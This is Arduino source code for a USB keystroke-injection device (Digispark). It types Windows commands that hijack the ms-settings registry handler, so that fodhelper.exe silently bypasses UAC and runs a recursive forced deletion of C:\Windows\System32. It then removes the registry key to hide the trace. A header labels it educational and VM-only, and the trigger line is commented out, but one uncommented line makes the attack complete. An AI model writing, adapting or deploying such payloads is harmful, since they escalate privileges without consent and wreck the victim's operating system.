#include "DigiKeyboard.h"

// ============================================================
// ⛔ DESTRUCTIVE PAYLOAD — EDUCATIONAL USE ONLY — VM ONLY
//    Deletes System32 files with NO UAC prompt (fodhelper bypass).
//    Requires English (US) keyboard layout.
//    NOTE: may be patched on newest Win11 builds.
//    To disable execution, comment out runDlg("fodhelper.exe");
// ============================================================

// Type string slowly — print() drops chars on long commands!
void typeStr(const char* s) {
  for (const char* p = s; *p; p++) {
    DigiKeyboard.write((uint8_t)*p);
    DigiKeyboard.delay(50);
  }
}

void runDlg(const char* cmd) {
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(1500);
  typeStr(cmd);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(2000);
}

bool done = false;

void setup() {
}

void loop() {
  if (!done) {
    DigiKeyboard.delay(2000);

    // Step 1: hijack ms-settings handler -> del command runs elevated
    runDlg("reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /ve /d \"cmd /c del /f /s /q /a C:\\Windows\\System32\\*.*\" /f");

    // Step 2: empty DelegateExecute (required for bypass)
    runDlg("reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /v DelegateExecute /d \"\" /f");

    // Step 3: fodhelper auto-elevates -> runs payload, NO UAC
    // ⛔ TO EXECUTE: uncomment the line below (this triggers the delete!)
    // runDlg("fodhelper.exe");

    // Step 4: cleanup the hijacked key
    DigiKeyboard.delay(8000);
    runDlg("reg delete \"HKCU\\Software\\Classes\\ms-settings\" /f");

    done = true;
  }
  DigiKeyboard.delay(1000);
}
